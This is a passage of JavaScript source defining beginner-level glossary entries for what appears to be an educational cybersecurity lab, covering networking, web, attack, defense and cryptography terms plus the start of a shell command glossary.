  t("open-port", "Networking", "Open, closed and filtered", "What a scan can find at a port. Open means a program answered. Closed means the machine answered that nothing is there. Filtered means no useful answer came back, usually because of a firewall.", { names: ["open port", "open ports", "closed port", "filtered", "filtered port"], see: ["port", "port-scan", "firewall"] });
  t("protocol", "Networking", "Protocol", "An agreed set of rules for how two machines talk, like a shared language. HTTP and SSH are protocols.", { names: ["protocol", "protocols"], see: ["tcp", "http"] });
  t("packet", "Networking", "Packet", "A small piece of data travelling over a network. Anything large is cut into many packets, each marked with where it came from and where it is going.", { names: ["packet", "packets", "packet capture"], see: ["ip-address", "sniffing", "cmd:tcpdump"] });
  t("frame", "Networking", "Frame", "The wrapper that carries a packet across one local link, addressed with MAC addresses. Each router removes it and puts on a new one.", { names: ["Ethernet frame", "Ethernet frames", "Ethernet"], see: ["packet", "mac-address"] });
  t("tcp", "Networking", "TCP", "A way of sending data that checks everything arrived and in the right order. It is used for web pages, SSH and email.", { names: ["TCP"], see: ["handshake", "udp", "port"] });
  t("udp", "Networking", "UDP", "A way of sending data without checking that it arrived. It is fast, so it suits calls, games and DNS lookups.", { names: ["UDP"], see: ["tcp", "dns"] });
  t("tcp-ip", "Networking", "TCP/IP", "The family of protocols the internet runs on. IP finds the right machine, and TCP makes sure the data arrives complete.", { names: ["TCP/IP"], see: ["tcp", "ip-address", "osi"] });
  t("handshake", "Networking", "TCP handshake", 'The three short messages that open a TCP connection: SYN ("can we talk?"), SYN-ACK ("yes, can you hear me?") and ACK ("yes").', { names: ["handshake", "three-way handshake", "TCP handshake", "SYN", "SYN-ACK", "ACK"], why: "Port scanners send a SYN and watch the reply to learn whether a port is open.", see: ["tcp", "port-scan"] });
  t("icmp", "Networking", "ICMP", 'The protocol machines use for short status messages, such as "I am here" or "that address cannot be reached". ping uses it.', { names: ["ICMP"], see: ["cmd:ping", "ping-sweep"] });
  t("ttl", "Networking", "TTL (time to live)", "In a packet, a counter that drops by one at every router, so that lost packets do not circle forever. In DNS, how many seconds an answer may be remembered.", { names: ["TTL", "time to live"], see: ["packet", "traceroute", "dns"] });
  t("traceroute", "Networking", "Traceroute", "A method that lists each router between you and another machine. It sends packets with a small TTL and notes which router reports each one as expired.", { names: ["traceroute", "tracepath"], see: ["ttl", "hop", "router"] });
  t("hop", "Networking", "Hop", "One step from router to router on the way to a destination.", { names: ["hop", "hops", "next hop"], see: ["traceroute", "router"] });
  t("osi", "Networking", "OSI model", "A way of describing networking as seven layers, from the cable at layer 1 to the application at layer 7. It helps you say where a problem is.", { names: ["OSI", "OSI model", "layer 2", "layer 3", "layer 4", "layer 7"], see: ["protocol", "tcp-ip"] });
  t("mac-address", "Networking", "MAC address", "The hardware address of a network card, such as 52:54:00:12:34:56. It is used only inside the local network.", { names: ["MAC", "MAC address", "MAC addresses"], why: "It is easy to change in software, so it is weak proof of identity.", see: ["arp", "ip-address", "switch"] });
  t("arp", "Networking", "ARP", 'How a machine finds the MAC address that goes with an IP address on the local network. It asks everyone, "who has this address?"', { names: ["ARP", "ARP table", "ARP cache"], why: "Nobody checks the answers, and that is what ARP spoofing abuses.", see: ["mac-address", "arp-spoofing"] });
  t("arp-spoofing", "Networking", "ARP spoofing", "Sending false ARP answers so that other machines deliver their traffic to you.", { names: ["ARP spoofing", "ARP poisoning"], see: ["arp", "mitm", "sniffing"] });
  t("dhcp", "Networking", "DHCP", "The service that hands out IP addresses automatically when a device joins a network. It also tells the device which router and DNS server to use.", { names: ["DHCP", "DHCP lease"], see: ["ip-address", "gateway", "dns"] });
  t("dns", "Networking", "DNS", "The phone book of the internet. It turns a name such as shop.tayri.lab into an IP address.", { names: ["DNS", "name server", "name servers", "DNS server"], see: ["dns-record", "domain", "cmd:dig"] });
  t("dns-record", "Networking", "DNS record", "One entry in DNS. A gives an IPv4 address, AAAA an IPv6 address, MX the mail server, NS the name server, CNAME another name, and TXT free text.", { names: ["DNS record", "DNS records", "A record", "A records", "MX record", "MX records", "TXT record", "TXT records", "CNAME", "CNAME record", "NS record", "AAAA record", "MX"], see: ["dns", "cmd:dig"] });
  t("zone-transfer", "Networking", "Zone transfer", "A request for a complete copy of the DNS records of a domain. It is meant for backup name servers.", { names: ["zone transfer", "zone transfers", "AXFR"], why: "If anyone may ask, an attacker gets a list of every machine name in one go.", see: ["dns", "reconnaissance"] });
  t("dns-spoofing", "Networking", "DNS spoofing", "Giving a false DNS answer so that a correct name leads to the wrong machine.", { names: ["DNS spoofing", "DNS poisoning", "DNS cache poisoning"], see: ["dns", "mitm", "phishing"] });
  t("domain", "Networking", "Domain name", "A readable name for a place on a network, such as tayri.lab. shop.tayri.lab is a subdomain of it.", { names: ["domain", "domains", "domain name", "domain names", "subdomain", "subdomains"], see: ["dns", "cmd:whois"] });
  t("router", "Networking", "Router", "A device that passes packets from one network to another. The one at home connects you to the internet.", { names: ["router", "routers", "routing"], see: ["gateway", "routing-table", "switch"] });
  t("switch", "Networking", "Switch", "A device that connects machines inside one network and sends each frame only to the machine it is meant for.", { names: ["network switch", "network switches"], see: ["mac-address", "router", "vlan"] });
  t("gateway", "Networking", "Default gateway", "The router a machine uses for every address outside its own subnet. It is the way out.", { names: ["gateway", "default gateway", "default route"], see: ["router", "routing-table"] });
  t("routing-table", "Networking", "Routing table", "The list a machine uses to decide where to send a packet next. See yours with ip r.", { names: ["routing table", "routing tables", "route", "routes"], see: ["gateway", "cmd:ip"] });
  t("network-interface", "Networking", "Network interface", "A connection point between a machine and a network, such as a cable socket or Wi-Fi. Linux names them eth0, wlan0 and so on.", { names: ["network interface", "network interfaces", "network card", "eth0"], see: ["ip-address", "mac-address", "loopback"] });
  t("loopback", "Networking", "Localhost", 'The address 127.0.0.1, which always means "this machine itself". A service that listens only there cannot be reached from other machines.', { names: ["localhost", "loopback", "127.0.0.1"], see: ["network-interface", "service", "bind"] });
  t("bind", "Networking", "Bind address", "The address a service listens on. 127.0.0.1 means only this machine can connect, and 0.0.0.0 means it listens on every IPv4 address the machine has.", { names: ["bound to", "bind address", "0.0.0.0"], see: ["loopback", "port"] });
  t("socket", "Networking", "Socket", "One end of a network connection, made of an IP address and a port.", { names: ["socket", "sockets"], see: ["port", "cmd:ss"] });
  t("nat", "Networking", "NAT", "What a home router does so that many devices can share one public address. It rewrites the addresses on packets and remembers which reply belongs to whom.", { names: ["NAT", "port forwarding"], see: ["private-ip", "public-ip", "router"] });
  t("lan", "Networking", "LAN", "A local network: the machines in one home, office or lab.", { names: ["LAN", "local network"], see: ["wan", "network", "switch"] });
  t("wan", "Networking", "WAN", "A network that joins places far apart. The internet is the largest one.", { names: ["WAN"], see: ["lan", "router"] });
  t("vlan", "Networking", "VLAN", "A way to split one physical switch into separate networks, so that guests and servers do not share one.", { names: ["VLAN", "VLANs"], see: ["segmentation", "switch"] });
  t("segmentation", "Networking", "Network segmentation", "Dividing a network into parts with controlled crossings between them.", { names: ["segmentation", "network segmentation", "segment", "segments"], why: "An attacker who breaks into one part does not automatically reach the rest.", see: ["vlan", "dmz", "lateral-movement"] });
  t("dmz", "Networking", "DMZ", "A separate zone for machines the public may reach, such as a web server. If one is broken into, the internal network is still behind another firewall.", { names: ["DMZ"], see: ["segmentation", "firewall"] });
  t("vpn", "Networking", "VPN", "An encrypted tunnel to another network. Staff use one to reach internal systems safely from outside.", { names: ["VPN", "VPNs"], see: ["encryption", "private-ip"] });
  t("proxy", "Networking", "Proxy", "A machine that passes requests on for someone else. The other side sees the proxy instead of the real sender.", { names: ["proxy", "proxies", "reverse proxy"], see: ["nat", "vpn"] });
  t("bandwidth", "Networking", "Bandwidth", "How much data a connection can carry per second.", { names: ["bandwidth"], see: ["latency", "ddos"] });
  t("latency", "Networking", "Latency", "How long data takes to get there, measured in milliseconds. ping shows the time there and back.", { names: ["latency", "round trip", "round-trip time"], see: ["cmd:ping", "bandwidth"] });
  t("ssh-protocol", "Networking", "SSH", "The standard way to control another machine through an encrypted terminal. It normally listens on port 22.", { names: ["SSH", "OpenSSH", "Secure Shell"], why: "It is guessed at constantly on the internet, so use keys and turn off root login.", see: ["cmd:ssh", "ssh-key", "sshd-config"] });
  t("ftp", "Networking", "FTP", "An old way to move files between machines. It sends passwords without encryption, so use SFTP or scp instead.", { names: ["FTP"], see: ["cmd:scp", "plaintext"] });
  t("telnet", "Networking", "Telnet", "An old way to control another machine. Everything, passwords included, travels unencrypted, which is why SSH replaced it.", { names: ["telnet", "Telnet"], see: ["ssh-protocol", "plaintext", "sniffing"] });
  t("smb", "Networking", "SMB", "The protocol Windows uses to share files and printers, on port 445. Samba is the version for Linux.", { names: ["SMB", "Samba"], see: ["port", "ransomware"] });
  t("http", "Web", "HTTP", "The language browsers and web servers speak. The browser sends a request and the server sends a response. Nothing in it is encrypted.", { names: ["HTTP"], see: ["https", "http-status", "http-header"] });
  t("https", "Web", "HTTPS", "HTTP inside an encrypted connection, normally on port 443. Others on the network cannot read or change what you send. It does not prove that the site is honest.", { names: ["HTTPS"], see: ["tls", "http", "certificate"] });
  t("url", "Web", "URL", "A web address. It names the protocol, the host, the page and often some input after a question mark, as in ?category=bags.", { names: ["URL", "URLs", "web address"], see: ["parameter", "http"] });
  t("parameter", "Web", "Parameter", "A piece of input sent to a web page, such as category=bags. Anyone can change it, so the server must never trust it.", { names: ["parameter", "parameters", "query string"], see: ["url", "sql-injection", "input-validation"] });
  t("http-status", "Web", "HTTP status code", "The three-digit result of a web request. 200 is fine, 302 sends you to another page, 401 asks you to log in, 403 is forbidden, 404 is not found and 500 is an error in the server.", { names: ["status code", "status codes", "302", "401", "403", "404", "302 redirect"], see: ["http", "cmd:curl"] });
  t("http-header", "Web", "HTTP header", "Extra lines sent along with a web request or response, such as the browser type, cookies or the server software.", { names: ["HTTP header", "HTTP headers", "response headers", "request headers"], see: ["cookie", "cmd:curl"] });
  t("cookie", "Web", "Cookie", "A small piece of text a website stores in your browser and gets back with every request. A session cookie proves that you are logged in.", { names: ["cookie", "cookies", "session cookie", "session cookies"], why: "Whoever steals your session cookie can act as you without the password.", see: ["session", "xss"] });
  t("session", "Web", "Session", "The period during which a system remembers who you are after you log in.", { names: ["session", "sessions"], see: ["cookie"] });
  t("html", "Web", "HTML", "The code a web page is written in. Comments, written <!-- like this -->, do not show on the page, but anyone can read them in the source.", { names: ["HTML", "HTML comment", "page source"], see: ["escaping", "xss"] });
  t("javascript", "Web", "JavaScript", "The programming language that runs inside web pages.", { names: ["JavaScript"], see: ["xss", "html"] });
  t("api", "Web", "API", "A way for programs to ask another program for data or actions, instead of a person using a page.", { names: ["API", "APIs"], see: ["http", "parameter"] });
  t("nginx", "Web", "nginx", 'A popular web server, the software that receives web requests and sends back pages. Say it "engine x".', { names: ["nginx"], see: ["server", "http"] });
  t("robots", "Web", "robots.txt", "A public file that asks search engines to stay out of certain pages. It blocks nobody, and it can point attackers to the interesting ones.", { names: ["robots.txt"], see: ["reconnaissance", "cmd:gobuster"] });
  t("sql", "Web", "SQL", "The language used to ask a database for information, as in SELECT name FROM users.", { names: ["SQL"], see: ["database", "sql-injection"] });
  t("query", "Web", "Query", "A question put to a database or a search tool.", { names: ["query", "queries"], see: ["sql", "siem"] });
  t("sql-injection", "Web", "SQL injection", "Typing pieces of SQL into a form or web address so that the database runs them. It works when an app glues your input straight into its query.", { names: ["SQL injection", "SQLi"], why: "It can expose or change the whole database. Parameterized queries stop it.", see: ["union-select", "prepared-statement", "sql"] });
  t("union-select", "Web", "UNION SELECT", "SQL that adds the results of a second question to the first. In an injection it makes a harmless page show data from another table.", { names: ["UNION SELECT"], see: ["sql-injection", "sql"] });
  t("prepared-statement", "Web", "Parameterized query", "A safe way to build a database query. The SQL and the user input travel separately, so input can never turn into commands.", { names: ["parameterized query", "parameterized queries", "prepared statement", "prepared statements", "unsafe query builder", "query builder"], see: ["sql-injection", "input-validation"] });
  t("xss", "Web", "XSS (cross-site scripting)", "Getting a website to show your own JavaScript to other visitors, so that it runs in their browser. Stored XSS stays on the site, for example in a review.", { names: ["XSS", "stored XSS", "reflected XSS", "cross-site scripting"], why: "It can steal sessions or act in the name of a visitor. Escaping what the page shows stops it.", see: ["escaping", "cookie", "javascript"] });
  t("escaping", "Web", "Escaping", "Turning special characters into harmless text before showing them. The page then prints <script> on screen instead of running it.", { names: ["escape HTML", "escapes HTML", "escaping", "escape_html", "output encoding"], see: ["xss", "html"] });
  t("idor", "Web", "IDOR", "Short for insecure direct object reference. You change a number in a web address, such as id=1041 to id=1042, and see the data of someone else because the app never checks who is asking.", { names: ["IDOR", "invoice ownership", "invoice leak"], see: ["authorization", "parameter"] });
  t("lfi", "Web", "Path traversal and LFI", "Tricking a website into opening files it should not, often by adding ../ to climb out of the allowed folder. LFI stands for local file inclusion.", { names: ["LFI", "path traversal", "directory traversal", "local file inclusion"], see: ["parameter", "input-validation", "path"] });
  t("command-injection", "Web", "Command injection", "Adding your own shell command to input that a website passes to the system. After a ; or | the server runs yours as well.", { names: ["command injection", "ping tool"], why: "The attacker can run commands on the server itself.", see: ["shell", "input-validation", "reverse-shell"] });
  t("input-validation", "Web", "Input validation", "Checking that input looks the way it should before using it, and refusing the rest.", { names: ["input validation", "validate input"], see: ["sql-injection", "command-injection"] });
  t("authentication", "Web", "Authentication", "Proving who you are, for example with a password.", { names: ["authentication", "authenticate"], see: ["authorization", "mfa"] });
  t("authorization", "Web", "Authorization", "Deciding what you may do once the system knows who you are.", { names: ["authorization", "access control"], see: ["authentication", "idor"] });
  t("pentest", "Attack", "Penetration test", "An attack carried out with the permission of the owner, to find weaknesses before criminals do. It ends with a report.", { names: ["penetration test", "penetration testing", "pentest", "pentester"], see: ["scope", "reconnaissance"] });
  t("scope", "Attack", "Scope", "The list of systems you have permission to test. Anything outside it is off limits, and testing it can be a crime.", { names: ["scope", "in scope", "out of scope"], see: ["pentest"] });
  t("reconnaissance", "Attack", "Reconnaissance", "Gathering information before doing anything else: which machines exist, what they run and who uses them.", { names: ["reconnaissance", "recon"], see: ["enumeration", "port-scan", "ping-sweep"] });
  t("enumeration", "Attack", "Enumeration", "Listing the details of a target, such as users, shares, pages and software versions, to find a weak spot.", { names: ["enumeration", "enumerate"], see: ["reconnaissance", "banner"] });
  t("ping-sweep", "Attack", "Ping sweep", "Checking every address in a range to see which machines are switched on.", { names: ["ping sweep", "host discovery"], see: ["cmd:nmap", "icmp", "cidr"] });
  t("port-scan", "Attack", "Port scan", "Trying many ports on a machine to see which ones answer.", { names: ["port scan", "port scans", "port scanning", "port scanner", "scanning the network"], why: "It shows an attacker the possible ways in, and it is often the first sign of trouble a defender sees.", see: ["cmd:nmap", "open-port", "port"] });
  t("banner", "Attack", "Banner", "The short greeting a service sends when you connect. It often gives away the software name and version.", { names: ["banner", "banners", "banner grabbing"], see: ["enumeration", "cve", "cmd:nc"] });
  t("vulnerability", "Attack", "Vulnerability", "A weakness that lets someone do what they should not be able to do.", { names: ["vulnerability", "vulnerabilities", "vulnerable"], see: ["exploit", "cve", "patch"] });
  t("exploit", "Attack", "Exploit", "A method or program that takes advantage of a vulnerability.", { names: ["exploit", "exploits"], see: ["vulnerability", "payload"] });
  t("cve", "Attack", "CVE", "A public ID number for a known vulnerability, such as CVE-2021-44228. Everyone can then talk about the same problem.", { names: ["CVE", "CVEs"], see: ["vulnerability", "patch"] });
  t("zero-day", "Attack", "Zero-day", "A vulnerability that attackers know about before the maker has a fix.", { names: ["zero-day", "zero day"], see: ["vulnerability", "patch"] });
  t("payload", "Attack", "Payload", "The part of an attack that does the actual work once it gets in.", { names: ["payload", "payloads"], see: ["exploit", "reverse-shell"] });
  t("brute-force", "Attack", "Brute force", "Trying password after password until one works.", { names: ["brute force", "brute-force", "brute forcing", "password guessing", "guessing passwords"], why: "Long passwords, keys and automatic bans make it useless.", see: ["wordlist", "fail2ban", "cmd:hydra"] });
  t("wordlist", "Attack", "Wordlist", "A file full of likely passwords or page names, one per line, that a tool tries in turn.", { names: ["wordlist", "wordlists"], see: ["brute-force", "cracking"] });
  t("credential-stuffing", "Attack", "Credential stuffing", "Trying names and passwords leaked from one site on other sites. It works because people reuse passwords.", { names: ["credential stuffing", "reuse passwords", "password reuse", "reused password"], see: ["brute-force", "mfa"] });
  t("credentials", "Attack", "Credentials", "Whatever you log in with: a user name and password, or a key.", { names: ["credentials", "credential"], see: ["authentication", "ssh-key"] });
  t("cracking", "Attack", "Password cracking", "Working out a password from its hash by hashing guesses until one matches. Nothing is reversed; it is fast guessing.", { names: ["password cracking", "crack", "cracking", "cracked"], see: ["hash", "cmd:john", "salt"] });
  t("foothold", "Attack", "Foothold", "The first access an attacker gets on a system, usually as a normal user.", { names: ["foothold", "initial access"], see: ["privilege-escalation", "shell"] });
  t("privilege-escalation", "Attack", "Privilege escalation", "Going from a limited user to a more powerful one, usually root.", { names: ["privilege escalation", "privesc", "type:privesc"], why: "It often works through a small mistake, such as a sudo rule that is too generous.", see: ["root", "sudoers", "suid"] });
  t("reverse-shell", "Attack", "Reverse shell", "A shell where the victim machine connects out to the attacker. Many firewalls block incoming connections but let outgoing ones through.", { names: ["reverse shell", "reverse shells"], see: ["cmd:nc", "shell", "cmd:ss"] });
  t("backdoor", "Attack", "Backdoor", "A hidden way back into a system that skips the normal login.", { names: ["backdoor", "backdoors", "hidden account"], see: ["persistence", "cmd:useradd"] });
  t("persistence", "Attack", "Persistence", "What an attacker does to keep access after a restart or a password change, such as adding an account, a key or a scheduled job.", { names: ["persistence", "type:useradd"], see: ["backdoor", "cron", "ssh-key"] });
  t("lateral-movement", "Attack", "Lateral movement", "Moving from one broken-into machine to others on the same network.", { names: ["lateral movement", "pivot", "pivoting"], see: ["segmentation", "credentials"] });
  t("exfiltration", "Attack", "Exfiltration", "Copying stolen data out of the network.", { names: ["exfiltration", "exfiltrate"], see: ["kill-chain", "cmd:scp"] });
  t("kill-chain", "Attack", "Kill chain", "The usual stages of an attack: look around, break in, gain control, stay, then steal or destroy. Stopping any stage can stop the attack.", { names: ["kill chain"], see: ["reconnaissance", "privilege-escalation", "exfiltration"] });
  t("malware", "Attack", "Malware", "Any software made to do harm, including viruses, worms and ransomware.", { names: ["malware", "virus", "trojan", "worm"], see: ["ransomware", "ioc"] });
  t("ransomware", "Attack", "Ransomware", "Malware that encrypts your files and demands money for the key. Backups kept offline are the best answer to it.", { names: ["ransomware"], see: ["malware", "encryption", "containment"] });
  t("phishing", "Attack", "Phishing", "A fake message that tricks someone into giving up a password or opening a harmful file.", { names: ["phishing", "spear phishing"], see: ["social-engineering", "mfa"] });
  t("social-engineering", "Attack", "Social engineering", "Tricking people instead of computers, for example by pretending to be IT support.", { names: ["social engineering"], see: ["phishing"] });
  t("sniffing", "Attack", "Sniffing", "Reading network traffic as it passes by. Encryption makes what is captured useless.", { names: ["sniffing", "sniff", "sniffer", "eavesdropping"], see: ["cmd:tcpdump", "packet", "encryption"] });
  t("mitm", "Attack", "Man in the middle", "An attacker who secretly sits between two machines and can read or change what they send.", { names: ["man in the middle", "man-in-the-middle", "MITM"], see: ["arp-spoofing", "tls", "sniffing"] });
  t("spoofing", "Attack", "Spoofing", "Pretending to be another machine or person by faking an address or a name.", { names: ["spoofing", "spoofed", "spoof"], see: ["arp-spoofing", "dns-spoofing"] });
  t("ddos", "Attack", "DoS and DDoS", "Overloading a service so that real users cannot reach it. In a DDoS the traffic comes from many machines at once.", { names: ["DoS", "DDoS", "denial of service", "SYN flood"], see: ["bandwidth", "handshake"] });
  t("red-team", "Attack", "Red team", "The people who play the attacker in an exercise.", { names: ["red team", "red vs blue", "red-vs-blue"], see: ["blue-team", "pentest"] });
  t("blue-team", "Defense", "Blue team", "The people who defend: they watch, harden and respond.", { names: ["blue team"], see: ["red-team", "soc"] });
  t("soc", "Defense", "SOC", "Security operations center. The team, and the room, that watches for attacks around the clock.", { names: ["SOC", "SOC console", "SOC analyst"], see: ["siem", "alert", "incident-response"] });
  t("siem", "Defense", "SIEM", "A system that collects the logs of all machines in one place, lets you search them and raises alerts. The Log Search window works like a small one.", { names: ["SIEM", "Log Search"], see: ["log", "alert", "detection-rule"] });
  t("alert", "Defense", "Alert", 'A message that something matched a detection rule. It says "look here"; it does not prove an attack.', { names: ["alert", "alerts"], see: ["false-positive", "detection-rule", "severity"] });
  t("detection-rule", "Defense", "Detection rule", "A description of suspicious behaviour that a system watches for, such as more than five failed logins in a minute.", { names: ["detection rule", "detection rules", "threshold"], see: ["alert", "siem", "false-positive"] });
  t("false-positive", "Defense", "False positive", "An alert about something harmless. Too many of them and people stop looking.", { names: ["false positive", "false positives", "false alarm"], see: ["alert", "detection-rule"] });
  t("severity", "Defense", "Severity", "How serious an alert or weakness is. Work on the highest first.", { names: ["severity"], see: ["alert", "triage"] });
  t("triage", "Defense", "Triage", "Quickly sorting alerts to decide what needs attention first.", { names: ["triage"], see: ["severity", "incident-response"] });
  t("incident", "Defense", "Incident", "An event that harms or threatens a system or its data, such as a break-in.", { names: ["incident", "incidents"], see: ["incident-response", "breach"] });
  t("incident-response", "Defense", "Incident response", "The planned steps after an attack is noticed: understand it, contain it, remove it, recover, and learn from it.", { names: ["incident response"], see: ["containment", "forensics", "incident"] });
  t("breach", "Defense", "Breach", "When someone gets into a system or to data they had no right to.", { names: ["breach", "breached", "intrusion"], see: ["incident", "exfiltration"] });
  t("containment", "Defense", "Containment", "Stopping an attack from spreading, for example by cutting a machine off from the network, before you clean up.", { names: ["containment", "contain the", "isolated host"], see: ["cmd:isolate", "incident-response"] });
  t("forensics", "Defense", "Forensics", "Collecting and studying evidence to work out what happened. Avoid changing the evidence while you do it.", { names: ["forensics", "forensic"], see: ["log", "timeline", "ioc"] });
  t("timeline", "Defense", "Timeline", "The events of an attack put in order of time. It shows how one step led to the next.", { names: ["timeline"], see: ["forensics", "log"] });
  t("ioc", "Defense", "Indicator of compromise", "A trace that suggests a break-in, such as a known bad address, a strange file or an account nobody created. Often shortened to IOC.", { names: ["indicator of compromise", "indicators of compromise", "IOC", "IOCs"], see: ["threat-hunting", "forensics"] });
  t("threat-hunting", "Defense", "Threat hunting", "Searching the logs for attackers that no alert has caught.", { names: ["threat hunting", "hunt", "hunting"], see: ["siem", "ioc"] });
  t("firewall", "Defense", "Firewall", "A filter that decides which network traffic is let through and which is blocked.", { names: ["firewall", "firewalls", "firewall rule", "firewall rules"], see: ["default-deny", "cmd:ufw", "port"] });
  t("default-deny", "Defense", "Default deny", "Blocking everything first and then allowing only what is needed. Anything you forget about stays closed.", { names: ["default deny", "deny incoming by default", "deny by default", "allowlist"], see: ["firewall", "least-privilege"] });
  t("ids", "Defense", "IDS and IPS", "Systems that watch network traffic for attacks. An IDS raises an alert, and an IPS also blocks the traffic.", { names: ["IDS", "IPS", "intrusion detection"], see: ["alert", "firewall"] });
  t("fail2ban", "Defense", "fail2ban", "A program that reads the logs and blocks an address after too many failed logins.", { names: ["fail2ban"], see: ["brute-force", "cmd:fail2ban-client", "firewall"] });
  t("hardening", "Defense", "Hardening", "Making a system harder to attack by removing what is not needed and tightening what is.", { names: ["harden", "hardening", "hardened"], see: ["attack-surface", "patch", "least-privilege"] });
  t("attack-surface", "Defense", "Attack surface", "Everything an attacker could try: open ports, web pages, accounts and people. Less is better.", { names: ["attack surface"], see: ["hardening", "port"] });
  t("least-privilege", "Defense", "Least privilege", "Giving each person and program only the rights they need and nothing more.", { names: ["least privilege"], see: ["sudoers", "permissions"] });
  t("defense-in-depth", "Defense", "Defense in depth", "Using several layers of protection, so that one failure is not the end.", { names: ["defense in depth"], see: ["firewall", "segmentation"] });
  t("patch", "Defense", "Patch", "An update that fixes a problem. Many break-ins use holes that already had one.", { names: ["patch", "patches", "patched", "patching"], see: ["vulnerability", "cve"] });
  t("mfa", "Defense", "Multi-factor authentication", "Asking for a second proof besides the password, such as a code on your phone. A stolen password alone is then not enough.", { names: ["multi-factor authentication", "two-factor authentication", "MFA", "2FA"], see: ["authentication", "phishing"] });
  t("sshd-config", "Defense", "sshd_config", "The settings file of the SSH server. PermitRootLogin decides whether root may log in, and PasswordAuthentication decides whether passwords are accepted.", { names: ["sshd_config", "/etc/ssh/sshd_config", "PermitRootLogin", "PasswordAuthentication"], see: ["ssh-protocol", "ssh-key", "hardening"] });
  t("honeypot", "Defense", "Honeypot", "A fake system set up to attract attackers. Nobody has a reason to touch it, so any visit is suspicious.", { names: ["honeypot", "honeypots"], see: ["alert", "ioc"] });
  t("backup", "Defense", "Backup", "A copy of your data kept somewhere else. One left on a public website is a gift to attackers.", { names: ["backup", "backups"], see: ["ransomware"] });
  t("encryption", "Crypto", "Encryption", "Scrambling data so that only someone with the right key can read it.", { names: ["encryption", "encrypt", "encrypted"], see: ["symmetric", "public-key", "encoding"] });
  t("decryption", "Crypto", "Decryption", "Turning encrypted data back into readable data with the right key.", { names: ["decryption", "decrypt", "decrypted"], see: ["encryption"] });
  t("encoding", "Crypto", "Encoding", "Writing data in another form, such as base64, so that it travels safely. There is no key, so it keeps nothing secret.", { names: ["encoding", "encoded", "decode"], see: ["cmd:base64", "encryption"] });
  t("plaintext", "Crypto", "Plain text", "Data that anyone can read, because it is not encrypted.", { names: ["plain text", "plaintext", "cleartext", "unencrypted"], see: ["encryption", "sniffing"] });
  t("symmetric", "Crypto", "Symmetric encryption", "Encryption where the same key locks and unlocks. It is fast, but both sides need to share the key safely. AES is the usual choice.", { names: ["symmetric encryption", "symmetric", "AES", "AES-256"], see: ["public-key", "encryption"] });
  t("public-key", "Crypto", "Public and private key", "A matched pair of keys. You can give the public one to anybody. The private one stays with you, and only it can undo what the public one locked.", { names: ["public key", "public keys", "private key", "private keys", "key pair", "asymmetric encryption"], see: ["ssh-key", "signature", "tls"] });
  t("ssh-key", "Crypto", "SSH key", "A pair of files used to log in without a password. The server holds the public half, in authorized_keys, and you keep the private half secret.", { names: ["SSH key", "SSH keys", "authorized_keys", "id_ed25519"], why: "A key cannot realistically be guessed, so servers that accept only keys shrug off password guessing.", see: ["public-key", "ssh-protocol"] });
  t("hash", "Crypto", "Hash", "A fixed-length fingerprint of some data. The same input always gives the same hash, and you cannot run it backwards to get the input.", { names: ["hash", "hashes", "hashed", "hashing", "password hash", "password hashes"], why: "Good systems store the hash of a password, never the password itself.", see: ["cracking", "salt", "md5"] });
  t("md5", "Crypto", "MD5", "An old, very fast hash. That speed makes it a bad choice for passwords, because attackers can try billions of guesses per second.", { names: ["MD5"], see: ["hash", "cracking", "bcrypt"] });
  t("sha256", "Crypto", "SHA-256", "A modern hash with no known practical weakness. Good for checking files. For passwords use a slow one such as bcrypt.", { names: ["SHA-256", "SHA256"], see: ["hash", "cmd:sha256sum", "bcrypt"] });
  t("bcrypt", "Crypto", "bcrypt", "A hash made for passwords. It is slow on purpose, which makes guessing expensive. Argon2 is a newer one built on the same idea.", { names: ["bcrypt", "Argon2"], see: ["hash", "salt"] });
  t("salt", "Crypto", "Salt", "Random text added to a password before hashing. Two people with the same password then get different hashes.", { names: ["salt", "salted", "salts"], see: ["hash", "cracking"] });
  t("integrity", "Crypto", "Integrity", "Being sure that data was not changed. Comparing hashes is a common way to check.", { names: ["integrity", "checksum", "checksums"], see: ["hash", "signature"] });
  t("signature", "Crypto", "Digital signature", "A mark made with a private key that anyone can check with the public key. It shows who made something and that it was not changed.", { names: ["digital signature", "digital signatures"], see: ["public-key", "certificate"] });
  t("tls", "Crypto", "TLS", "The encryption behind the padlock in your browser. It hides the traffic and checks that you reached the right server. SSL is its outdated ancestor.", { names: ["TLS", "SSL", "TLS/SSL", "SSL/TLS"], see: ["https", "certificate"] });
  t("certificate", "Crypto", "Certificate", "A digital ID card for a website. A trusted company, called a certificate authority, signs it to confirm who controls the domain.", { names: ["certificate", "certificates", "certificate authority"], see: ["tls", "signature"] });

  // src/glossary/commands.js
  var c2 = (what, x = {}) => ({ what, ...x });
  var CMD = {
    /* files */
    ls: c2("Shows what is in a folder. It is usually the first thing you type after arriving somewhere new. Files whose names start with a dot stay hidden unless you add -a.", { see: ["cmd:cd", "hidden-file", "permissions"] }),
    cd: c2('Moves you into another folder. Two dots mean "one folder up" and ~ means your home folder.', { see: ["cmd:pwd", "home-folder", "path"] }),
    pwd: c2('Prints the folder you are standing in right now. The letters stand for "print working directory".', { see: ["cmd:cd", "path"] }),
    cat: c2("Prints a whole file to the screen. Best for short files; use less or head for long ones.", { see: ["cmd:less", "cmd:head", "cmd:grep"] }),
    less: c2("Shows a long file. On a real system it opens a page at a time and you press q to leave.", { u: "less file", e: ["less /var/log/auth.log"], see: ["cmd:cat", "cmd:tail"] }),
    more: c2("An older, simpler way to read a long file.", { same: "less", u: "more file", e: ["more access.log"] }),
    cp: c2("Copies a file and leaves the original alone. Make a copy before you edit a settings file, so you can go back.", { see: ["cmd:mv"] }),
    mv: c2("Moves a file, or renames it if you give a new name in the same folder.", { see: ["cmd:cp"] }),
    rm: c2("Deletes a file. There is no recycle bin on the command line, so check the name first.", { see: ["cmd:rmdir"] }),
    rmdir: c2("Deletes a folder, but only if it is empty. That makes it safer than rm -r.", { u: "rmdir folder", e: ["rmdir old-notes"], see: ["cmd:rm", "cmd:mkdir"] }),
    mkdir: c2("Makes a new folder.", { see: ["cmd:rmdir"] }),
    touch: c2('Creates an empty file, or updates the "last changed" time of one that exists.', { see: ["cmd:stat"] }),
    nano: c2("Opens a file for editing. System settings belong to root, so you usually need sudo in front of it.", { see: ["config-file", "cmd:sed", "cmd:sudo"] }),
    vim: c2("A powerful text editor found on nearly every server. In this lab it opens the same editor window as nano.", { same: "nano", u: "vim file", e: ["vim notes.txt"] }),
    vi: c2("The original version of vim.", { same: "nano", u: "vi file", e: ["vi notes.txt"] }),
    edit: c2("Opens a file in the editor window.", { same: "nano", u: "edit file", e: ["edit notes.txt"] }),
